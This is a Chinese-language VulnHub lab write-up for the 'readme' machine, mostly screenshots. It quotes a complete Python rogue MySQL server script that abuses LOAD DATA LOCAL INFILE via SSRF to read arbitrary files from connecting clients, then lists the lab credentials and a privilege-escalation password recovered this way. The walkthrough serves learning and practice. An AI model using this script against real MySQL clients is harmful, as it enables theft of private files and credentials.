---
title: "VulnHub · readme"
published: 2024-10-11T13:09:00.000+00:00
description: "这里右键图片，可以发现目录： 我感觉是在提示我们使用文件读取，但是该怎么进行文件读取呢： SSRF是有本地文件读取的可能性的： 用的这个脚本： 在当前目录会生成一个文件： VU: julian P: I mean...WhoThoughtL"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

![](./img-04.webp)

![](./img-05.webp)

![](./img-06.webp)

![](./img-07.webp)

这里右键图片，可以发现目录：

![](./img-08.webp)

![](./img-09.webp)

![](./img-10.webp)

我感觉是在提示我们使用文件读取，但是该怎么进行文件读取呢：

SSRF是有本地文件读取的可能性的：

![](./img-11.webp)

[https://xz.aliyun.com/t/11225#toc-5](https://xz.aliyun.com/t/11225#toc-5)

用的这个脚本：

```
# -*- coding: utf-8 -*-
import socket
import os
import sys

#--------------------------------------------------------------------------------------------------------------------
port = int(sys.argv[1])
#--------------------------------------------------------------------------------------------------------------------

def mysql_get_file_content(sv, filename):
    conn, address = sv.accept()
    logpath = os.path.abspath('.') + "/log/" + address[0]
    if not os.path.exists(logpath):
        os.makedirs(logpath)
    # Conn from address)
    conn.sendall(
        "\x4a\x00\x00\x00\x0a\x35\x2e\x35\x2e\x35\x33\x00\x17\x00\x00\x00\x6e\x7a\x3b\x54\x76\x73\x61\x6a\x00\xff\xf7\x21\x02\x00\x0f\x80\x15\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x70\x76\x21\x3d\x50\x5c\x5a\x32\x2a\x7a\x49\x3f\x00\x6d\x79\x73\x71\x6c\x5f\x6e\x61\x74\x69\x76\x65\x5f\x70\x61\x73\x73\x77\x6f\x72\x64\x00")
    conn.recv(9999)
    # auth okay
    conn.sendall("\x07\x00\x00\x02\x00\x00\x00\x02\x00\x00\x00")
    conn.recv(9999)
    # want file...
    wantfile = chr(len(filename) + 1) + "\x00\x00\x01\xFB" + filename
    conn.sendall(wantfile)
    content = conn.recv(9999)
    conn.close()

    if len(content) > 4:
        with open(logpath + "/" + filename.replace("/", "_").replace(":", "_"), "w") as txt:
            txt.write(content)
        return True
    else:
        return False



# 开始监听
sv = socket.socket()
sv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sv.bind(("", port))
sv.listen(5)
print "Listen Begin in port "+str(port)

# 日志文件夹




# 循环监听
while True:
    filename = raw_input("请输入接下来你想读的文件名 (直接按回车退出): ")
    if filename == "":
        break
    res = mysql_get_file_content(sv, filename)
    if res:
        print "Read Success! ---> "+filename
    else:
        print "Not Found~ ---> "+filename
```

![](./img-12.webp)

![](./img-13.webp)

在当前目录会生成一个文件：

VU: julian

P: I_mean...WhoThoughtLettingTheMySQLClientTransmitFilesWasAGoodIdea?Sheesh

![](./img-14.webp)

这就是账号密码：

![](./img-15.webp)

## 提权

这里有两个文件，明显是不属于这里的：

![](./img-16.webp)

然后这里要逆向，把这串二进制字符串逆向出来，代码要求能力挺高的，暂且解决不了，密码如下：

So...YouFiguredOutHowToRecoverThisHuh?GGWPnoRE

![](./img-17.webp)